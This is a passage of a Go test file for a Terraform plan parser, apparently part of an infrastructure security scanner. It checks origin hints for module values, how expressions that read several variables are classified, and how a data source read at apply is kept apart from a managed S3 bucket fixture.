	require.NotNil(t, origins)
	require.Equal(t, map[string]interface{}{"origin": "", "moduleDir": "./modules/net"}, origins["ingress.cidr_blocks"])
	require.Equal(t, "module_hardcoded", origins["ingress.from_port"].(map[string]interface{})["origin"],
		"blocks agreeing on an origin keep it")
}

// A value the module computes gets an explicit unknown hint, distinct from an argument the module
// leaves out; it neither replaces nor contradicts a known origin of repeated blocks.
func TestOriginHints_UnknownExpression(t *testing.T) {
	doc := model.Document{
		"format_version": "1.0",
		"planned_values": map[string]interface{}{"root_module": map[string]interface{}{
			"child_modules": []interface{}{map[string]interface{}{
				"address": "module.s3",
				"resources": []interface{}{map[string]interface{}{
					"address": "module.s3.aws_s3_bucket.this", "mode": "managed",
					"type": "aws_s3_bucket", "name": "this", "values": map[string]interface{}{},
				}},
			}},
		}},
		"configuration": map[string]interface{}{"root_module": map[string]interface{}{
			"module_calls": map[string]interface{}{"s3": map[string]interface{}{
				"source": "./modules/s3",
				"module": map[string]interface{}{"resources": []interface{}{map[string]interface{}{
					"address": "aws_s3_bucket.this", "type": "aws_s3_bucket", "name": "this",
					"expressions": map[string]interface{}{
						"acl":    map[string]interface{}{"references": []interface{}{"local.acl"}},
						"bucket": map[string]interface{}{"constant_value": "logs"},
						"grant": []interface{}{
							map[string]interface{}{"id": map[string]interface{}{"references": []interface{}{"var.grantee"}}},
							map[string]interface{}{"id": map[string]interface{}{"references": []interface{}{"local.grantee"}}},
						},
					},
				}}},
			}},
		}},
	}
	got, err := parseTFPlan(doc)
	require.NoError(t, err)
	meta := got["_dd_tfplan_meta"].(map[string]interface{})["aws_s3_bucket"].(map[string]interface{})
	var origins map[string]interface{}
	for _, v := range meta {
		origins, _ = v.(map[string]interface{})["origin"].(map[string]interface{})
	}
	require.NotNil(t, origins)
	require.Equal(t, "unknown", origins["acl"].(map[string]interface{})["origin"])
	require.Equal(t, "module_hardcoded", origins["bucket"].(map[string]interface{})["origin"])
	require.Equal(t, "module_default", origins["grant.id"].(map[string]interface{})["origin"], "a computed block keeps the known origin")
}

// An expression reading several input variables (var.create ? var.kms_key : null) names none of
// them: the finding is reported on the module call rather than on one guessed input.
func TestClassifyExpression_SeveralVariables(t *testing.T) {
	call := &hcl_plan.ModuleCall{Expressions: map[string]*hcl_plan.Expression{"create": {}, "kms_key": {}}}
	expr := &hcl_plan.Expression{ExpressionData: &hcl_plan.ExpressionData{References: []string{"var.create", "var.kms_key"}}}
	origin, variable := classifyExpression(expr, call)
	require.Empty(t, origin)
	require.Empty(t, variable)

	same := &hcl_plan.Expression{ExpressionData: &hcl_plan.ExpressionData{References: []string{"var.kms_key", "local.default", "var.kms_key"}}}
	origin, variable = classifyExpression(same, call)
	require.Equal(t, "call", origin)
	require.Equal(t, "kms_key", variable)
}

// applyReadPlan plans a bucket and reads a data source of its type and name at apply, as Terraform
// writes them: planned_values lists both, sorted by address, the data source after the bucket, and
// prior_state the data source's earlier read.
const applyReadPlan = `{
  "format_version": "1.2",
  "planned_values": {"root_module": {"resources": [
    {"address": "aws_s3_bucket.this", "mode": "managed", "type": "aws_s3_bucket", "name": "this",
     "values": {"acl": "public-read-write"}},
    {"address": "data.aws_s3_bucket.this", "mode": "data", "type": "aws_s3_bucket", "name": "this",
     "values": {"bucket": "planned"}}
  ]}},
  "resource_changes": [
    {"address": "aws_s3_bucket.this", "mode": "managed", "type": "aws_s3_bucket", "name": "this",
     "change": {"actions": ["create"], "before": null, "after": {"acl": "public-read-write"}}},
    {"address": "data.aws_s3_bucket.this", "mode": "data", "type": "aws_s3_bucket", "name": "this",
     "action_reason": "read_because_dependency_pending",
     "change": {"actions": ["read"], "before": null, "after": {"bucket": "planned"}, "after_unknown": {"arn": true}}}
  ],
  "prior_state": {"format_version": "1.0", "values": {"root_module": {"resources": [
    {"address": "data.aws_s3_bucket.this", "mode": "data", "type": "aws_s3_bucket", "name": "this",
     "values": {"bucket": "earlier", "arn": "arn:aws:s3:::earlier"}}
  ]}}}
}`

// A data source the plan reads at apply is under data.<type>, with its planned values, change and
// metadata: not under resource.<type>, where it overwrote the managed resource of its type and name.
// Every parse path gives the sections the whole parse gives.
func TestParseTFPlan_DataSourceReadAtApply(t *testing.T) {
	for name, content := range map[string][]byte{
		"indented": []byte(applyReadPlan),
		"minified": func() []byte {
			var compact bytes.Buffer
			require.NoError(t, json.Compact(&compact, []byte(applyReadPlan)))
			return compact.Bytes()
		}(),
		"without prior state": func() []byte {
			var plan map[string]interface{}
			require.NoError(t, json.Unmarshal([]byte(applyReadPlan), &plan))
			delete(plan, "prior_state")
			b, err := json.MarshalIndent(plan, "", "  ")
			require.NoError(t, err)
			return b
		}(),
	} {
		t.Run(name, func(t *testing.T) {
			p := &Parser{}
			_, whole, _, _, err := p.Parse(context.Background(), content, "plan.json", 15)
			require.NoError(t, err)
			require.Len(t, whole, 1)
			doc := whole[0]
			require.JSONEq(t, `{"this": {"acl": "public-read-write"}}`, withoutLineMarkers(t, doc["resource"].(map[string]interface{})["aws_s3_bucket"]))
			require.JSONEq(t, `{"this": {"bucket": "planned"}}`, withoutLineMarkers(t, doc["data"].(map[string]interface{})["aws_s3_bucket"]))
			meta := doc[TfplanMetaKey].(map[string]interface{})
			managed := meta["aws_s3_bucket"].(map[string]interface{})["this"].(map[string]interface{})
			require.Equal(t, "aws_s3_bucket.this", managed[planAddressKey])
			require.Equal(t, "create", managed["plan_action"])
			read := meta["data.aws_s3_bucket"].(map[string]interface{})["this"].(map[string]interface{})
			require.Equal(t, "data.aws_s3_bucket.this", read[planAddressKey])
			require.Equal(t, "read", read["plan_action"], "the planned metadata is kept over the prior state's")
			require.JSONEq(t, `{"arn": true}`, withoutLineMarkers(t, read["after_unknown"]))

			light, ok := p.ParseUnannotated(content, "plan.json")
			require.True(t, ok)
			require.JSONEq(t, withoutLineMarkers(t, doc), mustJSON(t, light[0]))
			lineInfo, ok := p.ParseLineInfo(content, "plan.json")
			require.True(t, ok)
			require.JSONEq(t, mustJSON(t, doc["resource"]), mustJSON(t, lineInfo[0]["resource"]))
			data, ok := p.ParseLineInfoSection(content, "plan.json", "data")
			require.True(t, ok)
			require.JSONEq(t, mustJSON(t, doc["data"]), mustJSON(t, data))
			metaLineInfo, ok := p.ParseLineInfoSection(content, "plan.json", TfplanMetaKey)
			require.True(t, ok)
			require.JSONEq(t, withoutLineMarkers(t, meta), mustJSON(t, metaLineInfo))
		})
	}
}
